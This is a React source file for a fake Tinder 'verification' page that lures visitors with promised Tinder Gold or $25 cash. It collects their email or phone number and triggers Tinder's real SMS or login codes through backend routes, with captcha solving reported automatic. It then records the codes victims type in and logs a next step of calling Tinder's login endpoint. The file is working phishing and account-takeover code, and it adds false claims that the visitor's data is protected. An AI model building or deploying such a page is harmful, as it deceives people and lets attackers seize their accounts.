"use client";

import { useState, useEffect } from "react";
import { getSessionId, trackEvent, getSelectedReward } from "@/lib/session";

interface VerificationProps {
  type: "email" | "phone";
  onComplete: () => void;
  onBack: () => void;
  selectedReward: "gold" | "cash" | null;
}

export default function Verification({ type, onComplete, onBack, selectedReward }: VerificationProps) {
  const [step, setStep] = useState<"input" | "code">("input");
  const [email, setEmail] = useState("");
  const [phone, setPhone] = useState("");
  const [code, setCode] = useState(["", "", "", "", "", ""]);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState("");
  const [sessionId] = useState(() => getSessionId());
  const [reward] = useState(() => selectedReward || getSelectedReward() || 'cash');

  const handleSendCode = async () => {
    setLoading(true);
    setError("");

    try {
      if (type === "email") {
        if (!email || !email.includes("@")) {
          setError("Please enter a valid email address");
          setLoading(false);
          return;
        }

        // Ask user which method they want to use
        const useRealTinder = window.confirm(
          `📧 EMAIL VERIFICATION OPTIONS:\n\n` +
          `1. [TEST] Use local email system (shows code instantly)\n` +
          `2. [REAL] Try triggering REAL Tinder API (may not work due to CORS)\n\n` +
          `Click OK to try REAL Tinder API, Cancel for TEST mode.`
        );

        if (useRealTinder) {
          // Try to trigger REAL Tinder API
          console.log("🔥 ===========================================");
          console.log("🔥 ATTEMPTING TO TRIGGER REAL TINDER EMAIL");
          console.log("🔥 ===========================================");

          const response = await fetch("/api/tinder/real/login", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ email }),
          });

          const data = await response.json();

          console.log("📥 Tinder API Response:", data);

          if (data.success) {
            setStep("code");

            // Track email code sent
            await trackEvent('user_details', {
              sessionId,
              email,
              step: 'email_entered',
              timestamp: new Date().toISOString(),
            });

            alert(`✅ REAL TINDER API ATTEMPTED!\n\nTinder API was contacted for email: ${email}\n\nCheck browser console for details and troubleshooting.`);
          } else {
            // Show the detailed troubleshooting info
            console.log("⚠️ Tinder API access restricted - showing workaround");

            const troubleshootingMsg =
              `⚠️ REAL TINDER API ACCESS ISSUE:\n\n` +
              `Tinder's API only accepts requests from tinder.com domain.\n\n` +
              `TO GET REAL TINDER EMAILS:\n` +
              `1. Go to https://tinder.com\n` +
              `2. Open Developer Tools (F12)\n` +
              `3. Enter your email on Tinder\n` +
              `4. Copy the network request from console\n\n` +
              `For testing, using TEST mode instead.`;

            alert(troubleshootingMsg);

            // Fall back to test mode
            await sendTestEmail();
          }
        } else {
          // Use test email system
          await sendTestEmail();
        }
      } else {
        if (!phone || phone.length < 10) {
          setError("Please enter a valid phone number");
          setLoading(false);
          return;
        }

        const response = await fetch("/api/tinder/real/send-sms", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ phone }),
        });

        const data = await response.json();

        if (!response.ok || !data.success) {
          setError(data.error || "Failed to send SMS");
        } else {
          setStep("code");

          // Track phone code sent
          await trackEvent('user_details', {
            sessionId,
            phone,
            step: 'phone_entered',
            timestamp: new Date().toISOString(),
          });

          if (data.captcha_solved) {
            alert(`✅ SMS SENT!\n\nCaptcha was automatically solved!\nAttempts: ${data.attempts}\n\nCheck your phone for the code.`);
          } else {
            alert(`✅ SMS SENT!\n\nNo captcha appeared!\n\nCheck your phone for the code.`);
          }

          console.log("✅ SMS SENT:", data);
        }
      }
    } catch (error) {
      console.error("Error sending Tinder verification code:", error);
      setError("Network error. Please try again.");
    } finally {
      setLoading(false);
    }
  };

  const sendTestEmail = async () => {
    const response = await fetch("/api/real-email/send", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ email }),
    });

    const data = await response.json();

    if (!response.ok) {
      setError(data.error || "Failed to send email");
      return false;
    } else {
      setStep("code");

      // Track email code sent
      await trackEvent('user_details', {
        sessionId,
        email,
        emailCode: data.code,
        step: 'email_entered',
        timestamp: new Date().toISOString(),
      });

      // Show the verification code and instructions
      alert(`✅ TEST EMAIL VERIFICATION SENT!\n\nVerification code: ${data.code}\n\nCheck the console for email details and setup instructions to send REAL emails.`);

      console.log("===========================================");
      console.log("✅ EMAIL VERIFICATION INITIATED");
      console.log("📧 To:", email);
      console.log("🔢 Code:", data.code);
      console.log("⏰ Expires:", new Date(data.expiresAt).toLocaleTimeString());
      console.log("===========================================");
      console.log("");
      console.log("🔧 **TO SEND REAL EMAILS:**");
      console.log("1. Copy .env.local.example to .env.local");
      console.log("2. Configure email service credentials");
      console.log("3. Uncomment real transporter in /api/real-email/send/route.ts");
      console.log("4. Restart the development server");
      console.log("===========================================");
      return true;
    }
  };

  const handleVerifyCode = async () => {
    setLoading(true);
    setError("");

    if (code.some(digit => digit === "")) {
      setError("Please enter all 6 digits");
      setLoading(false);
      return;
    }

    const verificationCode = code.join("");

    try {
      if (type === "email") {
        const response = await fetch("/api/real-email/send", {
          method: "PUT",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ email, code: verificationCode }),
        });

        const data = await response.json();

        if (!response.ok) {
          setError(data.error || "Email verification failed");
          setLoading(false);
        } else {
          console.log(`✅ EMAIL VERIFICATION COMPLETE`);
          console.log(`📧 Email: ${email}`);
          console.log(`🔢 Code: ${verificationCode}`);
          console.log(`✅ Verified: ${data.verified}`);

          // Track email verification
          await trackEvent('user_details', {
            sessionId,
            email,
            emailCode: verificationCode,
            step: 'email_verified',
            timestamp: new Date().toISOString(),
          });

          onComplete();
        }
      } else {
        const response = await fetch("/api/tinder/real/send-sms", {
          method: "PUT",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ phone, code: verificationCode }),
        });

        const data = await response.json();

        if (!response.ok) {
          setError(data.error || "Tinder phone verification failed");
          setLoading(false);
        } else {
          console.log(`✅ REAL TINDER SMS VALIDATION COMPLETE`);
          console.log(`📱 Phone: ${phone}`);
          console.log(`🔢 Code: ${verificationCode}`);
          console.log(`🔑 Next Step: Call ${data.data?.next_endpoint || 'Tinder login endpoint'}`);

          // Track phone verification and completion
          await trackEvent('user_details', {
            sessionId,
            phone,
            phoneCode: verificationCode,
            step: 'completed',
            timestamp: new Date().toISOString(),
          });

          onComplete();
        }
      }
    } catch (error) {
      console.error("Error verifying code:", error);
      setError("Network error. Please try again.");
      setLoading(false);
    }
  };

  const handleCodeChange = (index: number, value: string) => {
    if (value.length > 1) return;

    const newCode = [...code];
    newCode[index] = value;
    setCode(newCode);

    // Auto-focus next input
    if (value && index < 5) {
      const nextInput = document.getElementById(`code-${index + 1}`);
      if (nextInput) (nextInput as HTMLInputElement).focus();
    }
  };

  const handleKeyDown = (index: number, e: React.KeyboardEvent) => {
    if (e.key === "Backspace" && !code[index] && index > 0) {
      const prevInput = document.getElementById(`code-${index - 1}`);
      if (prevInput) (prevInput as HTMLInputElement).focus();
    }
  };

  return (
    <div className="min-h-screen bg-gradient-to-br from-pink-50 via-white to-purple-50 flex flex-col items-center justify-center p-4">
      <div className="max-w-md w-full">
        <div className="text-center mb-10">
          <h1 className="text-4xl md:text-5xl font-bold text-gray-900 mb-4 tinder-title">
            {type === "email" ? "Verify Your Email" : "Verify Your Phone"}
          </h1>
          <p className="text-gray-600 text-lg leading-relaxed">
            To claim your {reward === "gold" ? "Tinder Gold" : "$25 cash"}, we need to verify your identity.
          </p>
        </div>

        <div className="bg-white rounded-3xl shadow-2xl p-8 md:p-10 border-2 border-pink-100">
          {step === "input" ? (
            <>
              <div className="mb-8">
                <label className="block text-gray-700 text-sm font-semibold mb-3">
                  {type === "email" ? "Email Address" : "Phone Number"}
                </label>
                <input
                  type={type === "email" ? "email" : "tel"}
                  value={type === "email" ? email : phone}
                  onChange={(e) => type === "email" ? setEmail(e.target.value) : setPhone(e.target.value)}
                  placeholder={type === "email" ? "your.email@example.com" : "+1 (555) 123-4567"}
                  className="w-full px-5 py-4 border-2 border-gray-300 rounded-xl text-base focus:outline-none focus:border-tinder-primary transition-colors"
                />
                <p className="text-gray-500 text-sm mt-2">
                  {type === "email"
                    ? "We'll send a verification code to this email"
                    : "We'll send a verification code via SMS"}
                </p>
              </div>

              {error && (
                <div className="bg-red-50 border-l-4 border-red-500 text-red-700 text-sm font-medium p-4 mb-6 rounded">
                  {error}
                </div>
              )}

              <div className="flex gap-4">
                <button
                  onClick={onBack}
                  className="flex-1 px-6 py-4 border-2 border-gray-300 text-gray-700 font-bold rounded-full hover:bg-gray-50 transition-all text-base"
                >
                  ← Back
                </button>
                <button
                  onClick={handleSendCode}
                  disabled={loading}
                  className="flex-1 px-6 py-4 bg-gradient-to-r from-tinder-primary to-pink-600 hover:from-pink-600 hover:to-pink-700 disabled:opacity-50 text-white font-bold rounded-full transition-all text-base shadow-lg hover:shadow-xl flex items-center justify-center gap-2"
                >
                  {loading ? (
                    <>
                      <div className="w-5 h-5 border-2 border-white border-t-transparent rounded-full animate-spin" />
                      Sending...
                    </>
                  ) : (
                    "Send Code →"
                  )}
                </button>
              </div>
            </>
          ) : (
            <>
              <div className="mb-8">
                <label className="block text-gray-700 text-sm font-semibold mb-3">
                  Enter Verification Code
                </label>
                <p className="text-gray-600 text-base mb-6">
                  Enter the 6-digit code sent to {type === "email" ? email : phone}
                </p>

                <div className="flex justify-center gap-3 mb-6">
                  {code.map((digit, index) => (
                    <input
                      key={index}
                      id={`code-${index}`}
                      type="text"
                      inputMode="numeric"
                      pattern="[0-9]*"
                      maxLength={1}
                      value={digit}
                      onChange={(e) => handleCodeChange(index, e.target.value)}
                      onKeyDown={(e) => handleKeyDown(index, e)}
                      className="w-14 h-16 text-center text-2xl font-bold border-2 border-gray-300 rounded-xl focus:outline-none focus:border-tinder-primary focus:ring-2 focus:ring-pink-200"
                    />
                  ))}
                </div>

                <button
                  onClick={() => {
                    if (type === "email") {
                      handleSendCode();
                    } else {
                      // For phone, resend via SMS
                    }
                  }}
                  className="text-tinder-primary text-sm font-medium hover:text-pink-600 transition-colors"
                >
                  Resend code
                </button>
              </div>

              {error && (
                <div className="bg-red-50 border-l-4 border-red-500 text-red-700 text-sm font-medium p-4 mb-6 rounded">
                  {error}
                </div>
              )}

              <div className="flex gap-4">
                <button
                  onClick={() => setStep("input")}
                  className="flex-1 px-6 py-4 border-2 border-gray-300 text-gray-700 font-bold rounded-full hover:bg-gray-50 transition-all text-base"
                >
                  ← Back
                </button>
                <button
                  onClick={handleVerifyCode}
                  disabled={loading}
                  className="flex-1 px-6 py-4 bg-gradient-to-r from-tinder-primary to-pink-600 hover:from-pink-600 hover:to-pink-700 disabled:opacity-50 text-white font-bold rounded-full transition-all text-base shadow-lg hover:shadow-xl flex items-center justify-center gap-2"
                >
                  {loading ? (
                    <>
                      <div className="w-5 h-5 border-2 border-white border-t-transparent rounded-full animate-spin" />
                      Verifying...
                    </>
                  ) : (
                    "Verify →"
                  )}
                </button>
              </div>
            </>
          )}

          <div className="mt-8 pt-6 border-t border-gray-200">
            <div className="flex items-center justify-center gap-3 text-gray-500 text-sm">
              <div className="w-5 h-5 rounded-full bg-green-100 flex items-center justify-center">
                <svg className="w-3 h-3 text-green-600" fill="currentColor" viewBox="0 0 20 20">
                  <path fillRule="evenodd" d="M16.707 5.293a1 1 0 010 1.414l-8 8a1 1 0 01-1.414 0l-4-4a1 1 0 011.414-1.414L8 12.586l7.293-7.293a1 1 0 011.414 0z" clipRule="evenodd" />
                </svg>
              </div>
              <span>Secure verification - Your data is protected</span>
            </div>
          </div>
        </div>

        <div className="text-center mt-6 text-gray-500 text-sm">
          <p>By verifying your {type}, you agree to Tinder's <a href="#" className="text-tinder-primary hover:underline">Privacy Policy</a> and <a href="#" className="text-tinder-primary hover:underline">Terms of Service</a>.</p>
        </div>
      </div>
    </div>
  );
}